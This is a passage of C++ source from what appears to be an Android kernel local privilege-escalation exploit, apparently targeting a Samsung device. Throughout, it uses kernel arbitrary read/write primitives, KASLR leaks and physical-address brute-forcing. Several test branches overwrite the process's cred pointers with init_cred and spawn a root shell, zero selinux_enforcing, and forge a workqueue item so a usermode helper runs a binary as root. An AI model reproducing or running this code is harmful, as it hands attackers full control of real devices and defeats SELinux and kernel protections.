            // Trigger aio_fsync work on CPU0's bound system_wq.
            aio_context_t ctx = 0;
            long ir = syscall(__NR_io_setup, 16, &ctx);
            int aio_fd = aio_log_fd;
            struct iocb cb; memset(&cb, 0, sizeof(cb));
            cb.aio_fildes = aio_fd; cb.aio_lio_opcode = IOCB_CMD_FSYNC; cb.aio_data = 0x5050;
            struct iocb *cbs[1] = {&cb};
            ir = syscall(__NR_io_submit, ctx, 1, cbs);
            fprintf(stdout, "[pipe] io_submit=%ld errno=%d\n", ir, errno);
            fflush(stdout);
            sleep(2);
            unsigned char rrbuf[4096];
            ssize_t rrn = read(pp[0], rrbuf, 4096);
            int rval = 0; if (rrn >= 0x50) memcpy(&rval, rrbuf + 0x4c, 4);
            fprintf(stdout, "[pipe] readback rn=%zd retval=%d complete_after=0x%lx\n",
                    rrn, rval, (unsigned long)0);
            fflush(stdout);
            fsync(1);
            for (;;) pause();
        }
        if (getenv("WQDIAG")) {
            // Minimal baseline + write-persistence experiment, no linking/trigger.
            FSYNC_LOG = false;
            std::vector<unsigned long> zd;
            p.read_link_direct(pool + 0x18, zd, 3, 1);
            unsigned long b_next = zd.size() > 2 ? zd[2] : 0;
            pstr("[wqdiag] baseline mem[pool+0x28]=");
            pstr(ultohex(b_next).c_str()); pstr("\n");
            // Write a harmless marker into watchdog_ts (pool+0x20), layout1.
            unsigned long marker = LINK_LOCK_START + 0x300UL + kaslr_slide;
            p.write_link_direct(pool + 0x20 - kaslr_slide, marker, 1);
            p.read_link_direct(pool + 0x20, zd, 3, 1);
            pstr("[wqdiag] wrote watchdog_ts marker=");
            pstr(ultohex(marker).c_str());
            pstr(" read_d0=");
            pstr(ultohex(zd.size() > 0 ? zd[0] : 0).c_str());
            pstr("\n");
            // Directly try the same value link B uses: memory[pool+0x28] = entry.
            unsigned long ent = waiter - 8;
            p.write_link_direct(pool + 0x28 - kaslr_slide, ent, 1);
            p.read_link_direct(pool + 0x28, zd, 3, 1);
            pstr("[wqdiag] wrote entry=");
            pstr(ultohex(ent).c_str());
            pstr(" read_d0=");
            pstr(ultohex(zd.size() > 0 ? zd[0] : 0).c_str());
            pstr(" read_d2=");
            pstr(ultohex(zd.size() > 2 ? zd[2] : 0).c_str());
            pstr("\n[wqdiag] done, pausing\n");
            FSYNC_LOG = true;
            fflush(stdout);
            fsync(1);
            for (;;) pause();
        }

        unsigned long W = waiter + 0x50;          // fake subprocess_info / work_struct
        unsigned long P = (W + 0x70 + 0xffUL) & ~0xffUL;  // 256-byte aligned fake pwq
        if (P < W + 0xa0 || P + 0x20 > waiter + 0x1f0) {
            Print("wqroot")("no room for aligned fake pwq: W=0x", ultohex(W), " P=0x", ultohex(P));
            for (;;) pause();
        }
        unsigned char blk[416];
        memset(blk, 0, sizeof(blk));
        auto put64 = [&](unsigned long addr, unsigned long v) {
            size_t off = (size_t)(addr - (waiter + 0x50));
            if (off + 8 > sizeof(blk)) { Print("wqroot")("payload oob at ", ultohex(addr)); for (;;) pause(); }
            memcpy(blk + off, &v, 8);
        };
        auto put32 = [&](unsigned long addr, unsigned int v) {
            size_t off = (size_t)(addr - (waiter + 0x50));
            if (off + 4 > sizeof(blk)) { Print("wqroot")("payload oob at ", ultohex(addr)); for (;;) pause(); }
            memcpy(blk + off, &v, 4);
        };
        auto putbytes = [&](unsigned long addr, const void *src, size_t len) {
            size_t off = (size_t)(addr - (waiter + 0x50));
            if (off + len > sizeof(blk)) { Print("wqroot")("payload oob at ", ultohex(addr)); for (;;) pause(); }
            memcpy(blk + off, src, len);
        };
        unsigned long umh_func = 0xffffff80080d84f4UL + kaslr_slide;
        // The linked entry must be work_ptr+8.  We will finally repaint the raw
        // vregs block at V=waiter-16, so the fake work/subprocess_info starts at
        // V and its entry is V+8 == waiter-8.  Link that address from the start.
        unsigned long V = waiter - 16;
        unsigned long entry = V + 8;
        put64(W + 0x00, P | 0xf5UL);  // real pwq ptr in bits[63:8], color=WORK_NO_COLOR(15), PWQ|PENDING
        put64(W + 0x08, head);        // entry.next
        put64(W + 0x10, head);        // entry.prev
        put64(W + 0x18, umh_func);    // work.func
        put64(W + 0x20, 0);           // complete = NULL
        put64(W + 0x28, W + 0x70);    // path
        put64(W + 0x30, W + 0x88);    // argv
        put64(W + 0x38, W + 0x98);    // envp
        put64(W + 0x40, 0);           // file
        put32(W + 0x48, 2);           // wait = UMH_WAIT_PROC (worker waits, never reaches kfree)
        put32(W + 0x4c, 0);           // retval
        put64(W + 0x50, 0);           // pid + padding
        put64(W + 0x58, 0);           // init
        put64(W + 0x60, 0);           // cleanup
        put64(W + 0x68, 0);           // data
        const char *path = "/data/local/tmp/r";
        putbytes(W + 0x70, path, strlen(path) + 1);
        put64(W + 0x88, W + 0x70);    // argv[0]
        put64(W + 0x90, 0);           // argv[1] = NULL
        put64(W + 0x98, 0);           // envp[0] = NULL
        // fake pool_workqueue at P (fully controlled bytes, no real-pwq counters touched)
        put64(P + 0x00, pool);
        put64(P + 0x08, wq);
        put32(P + 0x10, 0);           // work_color
        put32(P + 0x18, 0);           // refcnt (0 -> atomic_dec becomes -1 => put_pwq returns)
        memcpy(WAITER_EXTRA, blk, sizeof(blk));
        Print("wqroot")("payload V=0x", ultohex(V), " P=0x", ultohex(P),
                        " entry=0x", ultohex(entry), " func=0x", ultohex(umh_func));
        fflush(stdout);
        // Try to become a realtime task for the tiny critical window only.
        // If the shell lacks CAP_SYS_NICE this simply fails and is harmless.
        struct sched_param sp; memset(&sp, 0, sizeof(sp)); sp.sched_priority = 1;
        int rt_rc = sched_setscheduler(0, SCHED_FIFO, &sp);
        int rt_err = errno;
        // Prepare the final raw-painted fake subprocess_info BEFORE linking.
        // After link B the worklist points at entry_raw, so the window before
        // the raw repaint must be as short and syscall-free as possible.
        memset(PAINT, 0, sizeof(PAINT));
        PAINT[0] = pwq | 0xf5UL;              // real pwq | COLOR=15 | PWQ|PENDING
        PAINT[1] = head;                      // work.entry.next
        PAINT[2] = head;                      // work.entry.prev
        PAINT[3] = getenv("WQFUNC") ? std::stoul(getenv("WQFUNC"), nullptr, 16) + kaslr_slide
                                     : umh_func;  // work.func
        PAINT[5] = V + 0x68;                  // path
        PAINT[6] = V + 0x58;                  // argv -> {NULL} stored in init field
        PAINT[7] = V + 0x60;                  // envp -> {NULL} stored in cleanup field
        PAINT[9] = 2;                         // wait=UMH_WAIT_PROC
        memcpy((char *)PAINT + 0x68, "/data/local/tmp/x", 18);
        // fsync inside pstr during the final link would schedule F2FS work on
        // the very system_wq CPU0 pool we are linking into, allowing a worker
        // to consume entry_raw BEFORE the raw repaint. Disable blocking fsync
        // for the critical section; buffered write() logging is harmless.
        FSYNC_LOG = false;
        FAST_CRITICAL.store(true, std::memory_order_relaxed);
        // Do not insert diagnostic reads here: every layout1 read also performs
        // a parasitic store at (target+8).  Those stores can mutate the same
        // fields we are about to link (and waiter reads are ambiguous because
        // the read primitive itself dereferences the value it reports).
        auto write_rt = [&](unsigned long target, unsigned long val, int layout) {
            p.write_link_direct(target - kaslr_slide, val, layout);
        };
        // Step A: set head->prev = entry (list still has head->next == head, so
        // list_empty() stays true while the two writes are in flight).
        write_rt(head + 8, entry, 1);
        pstr("[wqroot] link step A done (head.prev=entry)\n");
        // Step B: signal repaints the full payload, then sets head->next=entry
        // and the layout1 parasitic store sets entry->prev=head. Final list:
        // head <-> entry. Now wake a CPU0 system_wq worker via PTY churn.
        PARK_WAITER.store(true, std::memory_order_release);
        write_rt(head, entry, 1);
        // NO readback/print/fsync here: immediately repaint the linked entry
        // with its final valid work_struct + subprocess_info bytes.
        // Keep setup_altstack calibration here: skipping it risks the RAW
        // signal landing in a wrong frame/being lost.  Logging is still fully
        // suppressed, so the window is much shorter than the earlier version.
        SKIP_CALIBRATION.store(false, std::memory_order_relaxed);
        RAW_PAINT.store(true, std::memory_order_release);
        p.paint_custom();
        RAW_PAINT.store(false, std::memory_order_release);
        SKIP_CALIBRATION.store(false, std::memory_order_relaxed);
        FAST_CRITICAL.store(false, std::memory_order_relaxed);
        FSYNC_LOG = true;
        Print("wqroot")("critical window scheduling: sched_setscheduler rc=", rt_rc,
                        " errno=", rt_err);
        Print("wqroot")("link A/B + immediate raw paint done (with FSYNC disabled in critical window)");
        fflush(stdout);
        Print("wqroot")("raw paint done: V=0x", ultohex(V), " data=0x", ultohex(PAINT[0]),
                        " path_ptr=0x", ultohex(PAINT[5]), " argv_ptr=0x", ultohex(PAINT[6]));
        fflush(stdout);
        // Now that the linked work bytes are valid, do the safe readback once.
        // A read uses W again and repaints its old fake-waiter layout over the
        // raw block, so FSYNC stays off and we immediately raw-paint again.
        FSYNC_LOG = false;
        std::vector<unsigned long> rb;
        p.read_link_direct(pool + 0x18, rb, 3, 1);
        unsigned long rb_next = rb.size() > 2 ? rb[2] : 0;
        RAW_PAINT.store(true, std::memory_order_release);
        p.paint_custom();
        RAW_PAINT.store(false, std::memory_order_release);
        FSYNC_LOG = true;
        Print("wqroot")("RAW_STATE next=0x", ultohex(rb_next),
                        " entry=0x", ultohex(entry), " head=0x", ultohex(head),
                        " next_is_entry=", rb_next == entry ? "YES" : "NO");
        fflush(stdout);
        // Queue one AIO fsync: aio_fsync() directly schedule_work()s on CPU0's
        // bound system_wq, waking the idle worker to consume our forged entry.
        aio_context_t ctx = 0;
        long ir = syscall(__NR_io_setup, 16, &ctx);
        fprintf(stdout, "[wqroot] io_setup=%ld errno=%d\n", ir, errno);
        fflush(stdout);
        int aio_fd = open("/data/local/tmp/wqroot.log", O_RDWR | O_CREAT, 0600);
        if (aio_fd < 0) aio_fd = open("/data/local/tmp/wqroot.log", O_RDONLY);
        fprintf(stdout, "[wqroot] aio_fd=%d errno=%d\n", aio_fd, errno);
        fflush(stdout);
        struct iocb cb; memset(&cb, 0, sizeof(cb));
        cb.aio_fildes = aio_fd; cb.aio_lio_opcode = IOCB_CMD_FSYNC; cb.aio_data = 0x5254;
        struct iocb *cbs[1] = {&cb};
        ir = syscall(__NR_io_submit, ctx, 1, cbs);
        fprintf(stdout, "[wqroot] io_submit=%ld errno=%d\n", ir, errno);
        fflush(stdout);
        // Do not call io_destroy: leave the AIO worker queued behind our forged item.
        for (;;) pause();
    }
    if (getenv("ENFORCE")) {
        // 最小验证：写 0 到 selinux_enforcing（layout2 零写），观察 SELinux 是否变 Permissive
        p.write_link_direct(0xffffff800a4df200UL, 0, 2);
        fprintf(stdout, "[ENFORCE] wrote 0 to selinux_enforcing\n");
        fflush(stdout);
        for (;;) pause();
    }
    if (getenv("TEST_ALT")) {
        setup_altstack();
        Print("main")("altstack setup returned");
        sleep(600);
        return 0;
    }
    if (getenv("DO_WRITE")) {
        int layout = getenv("LAYOUT") ? std::atoi(getenv("LAYOUT")) : 2;
        // safe validation target: jiffies_64 (data); value in bss tail.
        unsigned long val = LINK_BSS_STOP - 0x2000UL;
        p.write_link(0xffffff800ac07180UL, val, layout);
    }
    if (getenv("VERIFY")) {
        // 写一个可观察的全局变量 sysctl_tcp_mem[0]，然后外部读 /proc/sys/net/ipv4/tcp_mem
        unsigned long val = LINK_BSS_STOP - 0x2000UL;
        p.write_link(0xffffff800ac2c838UL, val, 1);  // sysctl_tcp_mem
    }
    if (getenv("VERIFY2")) {
        // 写 uinput_misc.minor = 0（layout2 写 *VICTIM=0），全局非 netns，写成功后 /dev/uinput 失效
        p.write_link(0xffffff800ad417d8UL, 0, 2);  // uinput_misc.minor
    }
    if (getenv("BOOTID")) {
        // 终极验证 layout=1 写指针：把 8 字节已知值写进 sysctl_bootid 前 8 字节，
        // 然后读 /proc/sys/kernel/random/boot_id 看前 8 个 hex 是否变化。
        unsigned long val = 0x4142434445464748UL;  // "HGFEDCBA"
        p.write_link(0xffffff800b4e4cecUL, val, 1); // sysctl_bootid (link)
    }
    if (getenv("BOOTID2")) {
        // layout=2 写 0 到 sysctl_bootid 前 8 字节：若 boot_id 变 00000000-...，则 layout2 确实写 VICTIM。
        p.write_link(0xffffff800b4e4cecUL, 0, 2); // sysctl_bootid (link), layout 2
        int bfd = open("/proc/sys/kernel/random/boot_id", O_RDONLY);
        char b[40] = {0};
        if (bfd >= 0) { read(bfd, b, 36); close(bfd); }
        fprintf(stdout, "[BOOTID2] boot_id=%s\n", b);
        fflush(stdout);
    }
    if (getenv("PADREAD")) {
        // 扫候选 phys_load：读直映射别名 sysctl_bootid 前 8 字节，对比 boot_id 前 8 字节。
        // 一致的那个 phys_load 就是本机物理加载地址。
        int bfd = open("/proc/sys/kernel/random/boot_id", O_RDONLY);
        char b[40] = {0};
        if (bfd >= 0) { read(bfd, b, 36); close(bfd); }
        // boot_id buffer 是 16 字节二进制 UUID；前 4 字节 = time_low。
        // 字符串 "c7caf7dc-..." 前 8 个 hex 字符解析成 time_low (0xc7caf7dc)。
        unsigned int bootid4 = 0;
        for (int i = 0; i < 8; ++i) {
            char c = b[i];
            unsigned int v = (c >= '0' && c <= '9') ? (c - '0') : (c - 'a' + 10);
            bootid4 = (bootid4 << 4) | v;
        }
        fprintf(stdout, "[PADREAD] boot_id=%s time_low=0x%08x\n", b, bootid4);
        fflush(stdout);
        for (unsigned long phys = 0xa4400000UL; phys <= 0xa4800000UL; phys += 0x80000UL) {
            unsigned long pad = DIRECT_MAP_BASE + (phys - P0_PHYS_OFFSET) - LINK_TEXT;
            unsigned long alias = 0xffffff800b4e4cecUL + pad;  // sysctl_bootid 的直映射别名
            std::vector<unsigned long> d;
            p.read_link_direct(alias, d, 1, 1);
            unsigned int v = (unsigned int)(d.empty() ? 0 : d[0]);
            fprintf(stdout, "  phys=0x%lx first4=0x%08x%s\n", phys, v,
                    (v == bootid4) ? "  <<< MATCH" : "");
            fflush(stdout);
        }
        for (;;) pause();
    }
    if (getenv("BRUTE_PAD")) {
        // 暴力枚举物理加载地址：每个候选用 PAD 直映射别名写 0 到 sysctl_bootid，看哪个让 boot_id 变 0
        unsigned long cands[] = {0xa0000000UL, 0xa0200000UL, 0xa0400000UL, 0xa0600000UL,
                                 0xa0800000UL, 0xa0a00000UL, 0xa0c00000UL, 0xa0e00000UL,
                                 0xa1000000UL, 0xa1200000UL, 0xa1400000UL, 0xa1600000UL,
                                 0xa1800000UL, 0xa1a00000UL, 0xa1c00000UL, 0xa1e00000UL,
                                 0xa2000000UL, 0xa2200000UL, 0xa2400000UL, 0xa2600000UL,
                                 0xa2800000UL, 0xa2a00000UL, 0xa2c00000UL, 0xa2e00000UL,
                                 0xa3000000UL, 0xa3200000UL, 0xa3400000UL, 0xa3600000UL,
                                 0xa3800000UL, 0xa3a00000UL, 0xa3c00000UL, 0xa3e00000UL,
                                 0xa4000000UL};
        for (size_t i = 0; i < sizeof(cands)/sizeof(cands[0]); ++i) {
            kaslr_slide = DIRECT_MAP_BASE + (cands[i] - P0_PHYS_OFFSET) - LINK_TEXT;
            fprintf(stdout, "[BRUTE %zu] phys=0x%lx pad=0x%lx\n", i, cands[i], kaslr_slide);
            fflush(stdout);
            p.write_link(0xffffff800b4e4cecUL, 0, 2);
            int bfd = open("/proc/sys/kernel/random/boot_id", O_RDONLY);
            char b[40] = {0};
            if (bfd >= 0) { read(bfd, b, 36); close(bfd); }
            fprintf(stdout, "  boot_id=%s\n", b);
            fflush(stdout);
        }
        for (;;) pause();
    }
    if (getenv("READTEST")) {
        // 读原语测试：读 sysctl_tcp_mem（3 个 ULONG），data[0]/[2] 应与 /proc/sys/net/ipv4/tcp_mem 一致。
        // layout1 寄生写会覆盖 target+8（data[1]），所以 data[1] 是垃圾（=.data 字段地址），属预期。
        std::vector<unsigned long> data;
        p.read_link(0xffffff800ac2c838UL, data, 3, 1);
        Print("main")("READ data0=", ultohex(data[0]), " data1=", ultohex(data[1]), " data2=", ultohex(data[2]));
    }
    if (getenv("READCOPY")) {
        // 读 __arch_copy_from_user 的直映射别名前 16 字节，看运行时被 patch 后的第一条指令
        // (nop 0xd503201f = UAO 已支持走 NOP；mrs/msr = 走 PAN/ttbr0 切换)
        unsigned long pad_copy = 0xffffff800996a700UL + kaslr_slide;
        std::vector<unsigned long> d;
        p.read_link_direct(pad_copy, d, 2, 1);
        Print("main")("READCOPY copy=0x", ultohex(pad_copy), " [0]=0x", ultohex(d[0]), " [1]=0x", ultohex(d[1]));
        fflush(stdout);
        for (;;) pause();
    }
    if (getenv("CURRETEST")) {
        int cpu = sched_getcpu();
        std::vector<unsigned long> d;
        p.read_link(0xffffff800ac1ee58UL + (unsigned long)cpu * 8, d, 1, 1);
        unsigned long off = d[0];
        Print("main")("CUR cpu=", cpu, " off=0x", ultohex(off));
        fflush(stdout);
        unsigned long entry_va = 0xffffff800a706070UL + off;
        std::vector<unsigned long> d2;
        p.read_link_direct(entry_va, d2, 1, 1);
        unsigned long cur = d2[0];
        Print("main")("CUR entry_va=0x", ultohex(entry_va), " cur=0x", ultohex(cur));
        for (;;) pause();
    }
    if (getenv("LEAKTEST")) {
        extern unsigned long leak_my_mm(void);
        unsigned long mm = leak_my_mm();
        fprintf(stdout, "[LEAKTEST] my mm=0x%lx\n", mm);
        fflush(stdout);
        for (;;) pause();
    }
    if (getenv("SKBTEST")) {
        extern int skb_chain_prepare(void);
        int fd = skb_chain_prepare();
        fprintf(stdout, "[SKBTEST] read_fd=%d\n", fd);
        fflush(stdout);
        for (;;) pause();
    }
    if (getenv("FREELIST")) {
        // 读 zone 的 free_area[3] 各迁移类型链表头，定位 base 进了哪个链表。
        // contig_page_data.node_zones[ZONE_NORMAL=2].free_area[3].free_list[mt]
        unsigned long pgdat = 0xffffff800b2f88c0UL;
        auto rds = [](unsigned long a) -> unsigned long {
            std::vector<unsigned long> d;
            Prim::getInstance().read_link(a, d, 1, 1);
            return d[0];
        };
        unsigned long zsizes[] = {0x600, 0x800, 0xa00};
        for (auto zsz : zsizes) {
            unsigned long zone2 = pgdat + 2 * zsz;
            unsigned long fa3 = zone2 + 0xc0 + 3 * 104;
            fprintf(stdout, "[zsize 0x%lx] zone2=0x%lx fa3=0x%lx nr_free=", zsz, zone2, fa3);
            fprintf(stdout, "0x%lx\n", rds(fa3 + 96));
            fflush(stdout);
            for (int mt = 0; mt < 6; ++mt) {
                unsigned long fl = fa3 + (unsigned long)mt * 16;
                fprintf(stdout, "  mt=%d fl=0x%lx next=0x%lx\n", mt, fl, rds(fl));
                fflush(stdout);
            }
        }
        for (;;) pause();
    }
    if (getenv("MMDUMP")) {
        extern unsigned long leak_my_mm(void);
        unsigned long mm = leak_my_mm();
        Print("main")("mm=0x", ultohex(mm));
        if (!mm) { for (;;) pause(); }
        auto rd4 = [](unsigned long a) -> unsigned long {
            std::vector<unsigned long> d;
            Prim::getInstance().read_link_direct(a, d, 1, 1);
            return d.empty() ? 0 : (d[0] & 0xffffffffUL);
        };
        for (unsigned long off = 0x300; off <= 0x340; off += 0x10) {
            unsigned int lo = (unsigned int)rd4(mm + off);
            unsigned int hi = (unsigned int)rd4(mm + off + 4);
            fprintf(stdout, "  mm+0x%03lx: lo=0x%08x hi=0x%08x\n", off, lo, hi);
            fflush(stdout);
        }
        for (;;) pause();
    }
    if (getenv("SLABSCAN")) {
        auto rd4 = [](unsigned long a) -> unsigned long {
            std::vector<unsigned long> d;
            Prim::getInstance().read_link_direct(a, d, 1, 1);
            return d.empty() ? 0 : (d[0] & 0xffffffffUL);
        };
        // task_struct_cachep (.data) → kmem_cache (direct map)
        // proc_doulongvec_minmax: dc[0] 就是完整 8 字节值，不拼接
        std::vector<unsigned long> dc;
        Prim::getInstance().read_link(0xffffff800b345bf0UL, dc, 1, 1);
        unsigned long cache_full = dc.empty() ? 0 : dc[0];
        Print("main")("cache_full=0x", ultohex(cache_full));
        if (cache_full < 0xffffff8000000000ULL) { for (;;) pause(); }
        Print("main")("cache.size=0x", ultohex(rd4(cache_full + 0x18)));
        Print("main")("cache.object_size=0x", ultohex(rd4(cache_full + 0x1c)));
        Print("main")("cache.offset=0x", ultohex(rd4(cache_full + 0x20)));
        Print("main")("cache.name.lo=0x", ultohex(rd4(cache_full + 0x58)));
        for (unsigned long off : {0xc0UL, 0xc8UL, 0xd0UL, 0xd8UL, 0xe0UL, 0xe8UL, 0xf0UL, 0x100UL}) {
            unsigned long nlo = rd4(cache_full + off);
            Print("main")("cache+", ultohex(off), ".lo=0x", ultohex(nlo));
        }
        for (;;) pause();
    }
    if (getenv("TASKS")) {
        auto cands = perf_leak_tasks();
        unsigned long target = 0;
        int idx = 0;
        for (auto t : cands) {
            std::vector<unsigned long> d;
            p.read_link_direct(t + 0x800, d, 1, 1);
            unsigned long comm = d.empty() ? 0 : d[0];
            if (idx < 20) {
                char s[9] = {0};
                memcpy(s, &comm, 8);
                for (int k = 0; k < 8; k++) if (s[k] < 32 || s[k] > 126) s[k] = '.';
                fprintf(stdout, "  cand[%d]=0x%lx comm=0x%lx (%s)\n", idx, t, comm, s);
                fflush(stdout);
            }
            idx++;
            if (comm == 0x70616d645f796264ULL) {  /* "dby_dmap" */
                target = t;
                fprintf(stdout, "[TASKS] FOUND task=0x%lx\n", t);
                fflush(stdout);
                break;
            }
        }
        if (!target) {
            fprintf(stdout, "[TASKS] not found (%zu cands)\n", cands.size());
            fflush(stdout);
            for (;;) pause();
        }
        unsigned long init_cred_rt = 0xffffff800a4df0d0ULL + kaslr_slide;
        fprintf(stdout, "[TASKS] init_cred_rt=0x%lx\n", init_cred_rt);
        fflush(stdout);
        p.write_link_direct(target + 0x7f8 - kaslr_slide, init_cred_rt, 1);
        fprintf(stdout, "[TASKS] wrote init_cred -> cred(0x7f8)\n");
        fflush(stdout);
        pid_t pid = fork();
        if (pid == 0) {
            setresuid(0, 0, 0);
            setresgid(0, 0, 0);
            fprintf(stdout, "[TASKS] child uid=%d euid=%d gid=%d egid=%d\n",
                    getuid(), geteuid(), getgid(), getegid());
            fflush(stdout);
            if (getuid() == 0) execl("/system/bin/sh", "sh", nullptr);
            _exit(0);
        }
        int st = 0; waitpid(pid, &st, 0);
        fprintf(stdout, "[TASKS] child exited st=%d\n", st);
        fflush(stdout);
        for (;;) pause();
    }
    if (getenv("MMROOT")) {
        extern unsigned long leak_my_mm(void);
        unsigned long mm = leak_my_mm();
        Print("main")("mm=0x", ultohex(mm));
        if (!mm) { for (;;) pause(); }
        auto rd64 = [&](unsigned long a) -> unsigned long {
            std::vector<unsigned long> d;
            p.read_link_direct(a, d, 1, 0);  // layout0: MAIN 写走 __rb_change_child（Note20U 上真实发生）
            return d.empty() ? 0 : d[0];
        };
        unsigned long task = 0;
        for (unsigned long off : {0x310UL, 0x320UL, 0x318UL, 0x328UL}) {
            unsigned long t = rd64(mm + off);
            Print("main")("mm+", ultohex(off), "=0x", ultohex(t));
            if (t < 0xffffffc000000000ULL || t > 0xffffffd000000000ULL) continue;
            unsigned long comm = rd64(t + 0x800);
            Print("main")("  comm=0x", ultohex(comm));
            if (comm == 0x70616d645f796264ULL) { task = t; Print("main")("  MATCH"); break; }
        }
        if (!task) { Print("main")("task not found"); for (;;) pause(); }
        Print("main")("task=0x", ultohex(task));
        unsigned long cred = rd64(task + 0x7f8);
        unsigned long real_cred = rd64(task + 0x7f0);
        Print("main")("cred=0x", ultohex(cred), " real_cred=0x", ultohex(real_cred));
        unsigned long init_cred_rt = 0xffffff800a4df0d0ULL + kaslr_slide;
        Print("main")("init_cred_rt=0x", ultohex(init_cred_rt));
        p.write_link_direct(task + 0x7f8 - kaslr_slide, init_cred_rt, 1);
        p.write_link_direct(task + 0x7f0 - kaslr_slide, init_cred_rt, 1);
        Print("main")("wrote init_cred -> cred+real_cred");
        pid_t pid = fork();
        if (pid == 0) {
            setresuid(0, 0, 0);
            setresgid(0, 0, 0);
            fprintf(stdout, "[MMROOT] child uid=%d euid=%d gid=%d egid=%d\n",
                    getuid(), geteuid(), getgid(), getegid());
            fflush(stdout);
            if (getuid() == 0) execl("/system/bin/sh", "sh", nullptr);
            _exit(0);
        }
        int st = 0; waitpid(pid, &st, 0);
        fprintf(stdout, "[MMROOT] child st=%d\n", st);
        fflush(stdout);
        for (;;) pause();
    }
    if (getenv("TASKSWALK")) {
        // 1) perf 泄 KASLR slide（.text 运行时偏移，每次开机变）
        unsigned long slide = perf_text_base();
        Print("main")("slide=0x", ultohex(slide));
        if (slide == ~0ULL) { fprintf(stderr, "[TASKSWALK] perf slide leak failed\n"); fflush(stderr); for (;;) pause(); }
        // 2) perf 找 current task（sched_yield 触发 __schedule，采样 x27=current，投票 top1）
        unsigned long mytask = perf_find_task();
        Print("main")("mytask=0x", ultohex(mytask));
        fflush(stdout);
        if (!mytask) { for (;;) pause(); }
        // 3) leak_my_mm 预热：大量 futex 让写原语稳定（MMROOT 实测 4/4）
        unsigned long warm_mm = leak_my_mm();
        Print("main")("warmup mm=0x", ultohex(warm_mm));
        fflush(stdout);
        // init_cred 用运行时 VA（image + slide），不是直映射（image + PAD_OFFSET）。
        // 内核按 VA 解引用 cred 指针；直映射别名虽物理同页，但 RKP 可能校验指针范围。
        unsigned long init_cred_rt = 0xffffff800a4df0d0ULL + slide;
        Print("main")("init_cred_rt=0x", ultohex(init_cred_rt));
        fflush(stdout);
        // 真正提权：写 init_cred -> cred(0x7f8) + real_cred(0x7f0)，fork 子进程验证 uid
        p.write_link_direct(mytask + 0x7f8 - kaslr_slide, init_cred_rt, 1);
        p.write_link_direct(mytask + 0x7f0 - kaslr_slide, init_cred_rt, 1);
        Print("main")("wrote init_cred -> cred+real_cred");
        fflush(stdout);
        pid_t pid = fork();
        if (pid == 0) {
            setresuid(0, 0, 0);
            setresgid(0, 0, 0);
            fprintf(stdout, "[TASKSWALK] child uid=%d euid=%d gid=%d egid=%d\n",
                    getuid(), geteuid(), getgid(), getegid());
            fflush(stdout);
            if (getuid() == 0) execl("/system/bin/sh", "sh", nullptr);
            _exit(0);
        }
        int st = 0; waitpid(pid, &st, 0);
        fprintf(stdout, "[TASKSWALK] child st=%d\n", st);
        fflush(stdout);
        for (;;) pause();
    }
    if (getenv("WSEARCH")) {
        unsigned long slide = perf_text_base();
        unsigned long mytask = perf_find_task();
        Print("main")("mytask=0x", ultohex(mytask));
        fflush(stdout);
        if (!mytask) { for (;;) pause(); }
        WAITER_IDX = atoi(getenv("WSEARCH"));
        std::vector<unsigned long> d;
        Prim::getInstance().read_link_direct(mytask + 0x800, d, 1, 1);
        unsigned long c = d.empty() ? 0 : d[0];
        char s[9] = {0}; memcpy(s, &c, 8);
        for (int k = 0; k < 8; k++) if (s[k] < 32 || s[k] > 126) s[k] = '.';
        fprintf(stdout, "[WSEARCH] idx=%d comm=0x%lx (%s)\n", WAITER_IDX, c, s);
        fflush(stdout);
        for (;;) pause();
    }
    if (getenv("ZWRITE")) {
        unsigned long slide = perf_text_base();
        Print("main")("slide=0x", ultohex(slide));
        unsigned long mytask = perf_find_task();
        Print("main")("mytask=0x", ultohex(mytask));
        fflush(stdout);
        if (!mytask) { for (;;) pause(); }
        char nb[32] = {0};
        syscall(SYS_prctl, 16, nb, 0, 0, 0);
        fprintf(stdout, "[ZWRITE] comm_before=%s\n", nb);
        fflush(stdout);
        p.write_link_direct(mytask + 0x800 - kaslr_slide, 0, 2);
        fprintf(stdout, "[ZWRITE] wrote 0 to comm (layout2)\n");
        fflush(stdout);
        char na[32] = {0};
        syscall(SYS_prctl, 16, na, 0, 0, 0);
        fprintf(stdout, "[ZWRITE] comm_after=%s (len=%d)\n", na, (int)strlen(na));
        fflush(stdout);
        for (;;) pause();
    }
    if (getenv("SELFCHK")) {
        unsigned long slide = perf_text_base();
        Print("main")("slide=0x", ultohex(slide));
        unsigned long mytask = perf_find_task();
        Print("main")("mytask=0x", ultohex(mytask));
        fflush(stdout);
        if (!mytask) { for (;;) pause(); }
        auto rd = [](unsigned long a) -> unsigned long {
            std::vector<unsigned long> d;
            Prim::getInstance().read_link_direct(a, d, 1, 1);
            return d.empty() ? 0 : d[0];
        };
        // 1) 读 comm 验证 task 是不是本进程
        unsigned long c = rd(mytask + 0x800);
        char s[9] = {0}; memcpy(s, &c, 8);
        for (int k = 0; k < 8; k++) if (s[k] < 32 || s[k] > 126) s[k] = '.';
        fprintf(stdout, "[SELFCHK] comm=0x%lx (%s)\n", c, s);
        fflush(stdout);
        // 1b) 读 comm+8：若 PARASITIC(*(PAYLOAD+8)=VICTIM) 落地，这里应是 tcp_mem.data 地址
        unsigned long c8 = rd(mytask + 0x808);
        fprintf(stdout, "[SELFCHK] comm+8=0x%lx (tcp_mem.data=0x%lx)\n", c8, LINK_TCPMEM_DATA + kaslr_slide);
        fflush(stdout);
        // 2) 读 cred 指针（写之前）
        unsigned long cred0 = rd(mytask + 0x7f8);
        fprintf(stdout, "[SELFCHK] cred_before=0x%lx\n", cred0);
        fflush(stdout);
        // 3) 写 cred = init_cred
        unsigned long init_cred_rt = 0xffffff800a4df0d0ULL + slide;
        p.write_link_direct(mytask + 0x7f8 - kaslr_slide, init_cred_rt, 1);
        // 4) 读回 cred 指针（写之后）
        unsigned long cred1 = rd(mytask + 0x7f8);
        fprintf(stdout, "[SELFCHK] cred_after=0x%lx (expect 0x%lx)\n", cred1, init_cred_rt);
        fflush(stdout);
        for (;;) pause();
    }
    if (getenv("RQCURR")) {
        cpu_set_t set; CPU_ZERO(&set); CPU_SET(0, &set); sched_setaffinity(0, sizeof(set), &set);
        auto rd64 = [&](unsigned long a) -> unsigned long {
            std::vector<unsigned long> d;
            p.read_link_direct(a, d, 1, 1);
            return d.empty() ? 0 : d[0];
        };
        unsigned long percpu_off_rt = 0xffffff800ac1ee58UL + kaslr_slide;
        unsigned long runqueues_rt = 0xffffff800a713640UL + kaslr_slide;
        unsigned long pcs_rt = 0xffffff800a706000UL + kaslr_slide;
        unsigned long cpu0 = rd64(percpu_off_rt);
